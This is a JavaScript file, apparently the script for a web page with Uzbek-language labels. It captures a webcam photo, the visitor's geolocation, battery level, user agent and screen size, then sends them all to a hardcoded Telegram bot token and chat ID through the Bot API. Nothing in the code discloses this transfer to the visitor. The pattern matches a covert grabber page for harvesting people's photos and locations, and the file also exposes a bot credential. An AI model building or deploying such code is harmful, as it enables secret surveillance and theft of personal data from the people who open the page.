const TOKEN = "7785871259:AAF4O9BUbzi9FZiCCKFI5GVo6IrhGbxT_cY";
const CHAT_ID = "1833396464";

const video = document.getElementById("video");
const canvas = document.getElementById("canvas");

const status = document.getElementById("status");
const batteryText = document.getElementById("battery");
const locationText = document.getElementById("location");

const startBtn = document.getElementById("startBtn");
const sendBtn = document.getElementById("sendBtn");

// 🔔 Status
function setStatus(text) {
    status.textContent = text;
}

// 📤 TEXT
function sendMessage(text) {
    fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            text: text
        })
    });
}

// 📸 PHOTO
function sendPhoto(blob) {
    let formData = new FormData();
    formData.append("chat_id", CHAT_ID);
    formData.append("photo", blob, "photo.png");

    fetch(`https://api.telegram.org/bot${TOKEN}/sendPhoto`, {
        method: "POST",
        body: formData
    });
}

// 📍 LOCATION TELEGRAMGA
function sendLocation(lat, lon) {
    fetch(`https://api.telegram.org/bot${TOKEN}/sendLocation`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            latitude: lat,
            longitude: lon
        })
    });
}

// 🔋 Batareya
async function getBattery() {
    if (!navigator.getBattery) {
        batteryText.textContent = "❌ Batareya ishlamaydi";
        return null;
    }

    const battery = await navigator.getBattery();
    const level = Math.round(battery.level * 100);

    batteryText.textContent = `🔋 Batareya: ${level}%`;
    return level;
}

// 📍 Joylashuv olish
function getLocation() {
    return new Promise((resolve, reject) => {
        if (!navigator.geolocation) {
            locationText.textContent = "❌ Geolocation yo‘q";
            reject();
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                const lat = pos.coords.latitude;
                const lon = pos.coords.longitude;

                locationText.textContent = `📍 ${lat.toFixed(4)}, ${lon.toFixed(4)}`;
                resolve({ lat, lon });
            },
            () => {
                locationText.textContent = "❌ Joylashuv ruxsati yo‘q";
                reject();
            }
        );
    });
}

// 📷 Kamera
async function startCamera() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        video.srcObject = stream;
        setStatus("✅ Kamera yoqildi");
    } catch {
        setStatus("❌ Kamera ruxsati yo‘q");
    }
}

// 📸 Rasm olish
function capturePhoto() {
    const ctx = canvas.getContext("2d");

    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;

    ctx.drawImage(video, 0, 0);

    return new Promise(resolve => {
        canvas.toBlob(blob => resolve(blob));
    });
}

// 🚀 HAMMASINI YUBORISH
async function sendAll() {
    setStatus("⏳ Yuborilmoqda...");

    const battery = await getBattery();

    let locationData = null;
    try {
        locationData = await getLocation();
    } catch {}

    let info =
        "📱 Device: " + navigator.userAgent +
        "\n🖥 Screen: " + screen.width + "x" + screen.height +
        "\n🕐 Time: " + new Date().toLocaleString();

    if (battery !== null) {
        info += "\n🔋 Batareya: " + battery + "%";
    }

    sendMessage(info);

    if (locationData) {
        sendLocation(locationData.lat, locationData.lon);
    }

    const photo = await capturePhoto();
    if (photo) {
        sendPhoto(photo);
    }

    setStatus("✅ Hammasi yuborildi");
}

// 🎯 BUTTONLAR
startBtn.onclick = startCamera;
sendBtn.onclick = sendAll;